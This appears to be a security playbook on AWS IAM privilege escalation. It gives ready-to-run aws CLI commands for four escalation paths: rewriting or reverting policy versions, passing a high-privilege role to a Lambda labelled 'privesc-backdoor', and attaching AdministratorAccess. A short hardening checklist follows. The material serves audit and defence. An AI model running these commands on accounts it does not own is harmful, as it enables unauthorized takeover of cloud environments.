# AWS IAM Privilege Escalation & Audit Playbook

Identity and Access Management (IAM) is the primary attack surface and control plane in cloud environments. This guide documents common IAM privilege escalation paths, exploitation mechanics, and defensive audit rules.

---

## 1. Common IAM Escalation Vectors

### Vector A: `iam:CreatePolicyVersion`
If an attacker has `iam:CreatePolicyVersion` permissions on an existing managed policy attached to their user or role:
- **Mechanism:** Attackers can create a new version of the policy with administrative rights (`Action: *`, `Resource: *`) and set it as the default (`--set-as-default`).
- **Exploitation:**
  ```bash
  aws iam create-policy-version \
    --policy-arn <TARGET_POLICY_ARN> \
    --policy-document file://admin-policy.json \
    --set-as-default
  ```
- **Remediation:** Enforce permission boundaries and restrict `iam:CreatePolicyVersion` to privileged CI/CD pipelines.

### Vector B: `iam:SetDefaultPolicyVersion`
If an existing policy already contains an older version with elevated permissions:
- **Mechanism:** Attackers switch the active default version back to the permissive version without needing to create new policy text.
- **Exploitation:**
  ```bash
  aws iam set-default-policy-version \
    --policy-arn <TARGET_POLICY_ARN> \
    --version-id v2
  ```

### Vector C: `iam:PassRole` + `lambda:CreateFunction` / `lambda:InvokeFunction`
- **Mechanism:** If a principal has `iam:PassRole` for a role that has broader permissions (e.g., an Admin or PowerUser role) and can create or update a Lambda function, they can pass that role to a new Lambda function executing arbitrary AWS SDK calls.
- **Exploitation:**
  ```bash
  aws lambda create-function \
    --function-name privesc-backdoor \
    --runtime python3.11 \
    --role <HIGH_PRIV_ROLE_ARN> \
    --handler lambda_function.lambda_handler \
    --zip-file fileb://payload.zip
  ```

### Vector D: `iam:AttachUserPolicy` / `iam:AttachRolePolicy`
- **Mechanism:** Direct ability to attach managed policies to one's own identity or target identities.
- **Exploitation:**
  ```bash
  aws iam attach-user-policy \
    --user-name <ATTACKER_USER> \
    --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
  ```

---

## 2. Defensive Hardening Checklist

1. **Permission Boundaries:** Attach strict IAM Permission Boundaries to all self-service user/role creation workflows.
2. **SCP Enforcement:** Use AWS Organizations Service Control Policies (SCPs) to deny unauthorized IAM changes organization-wide.
3. **Auditing with Cloudsplaining & PMapper:**
   - Run graph-based permission analysis with `pmapper` to detect transitive escalation loops.
   - Run `cloudsplaining` to flag wildcard privileges in custom policies.
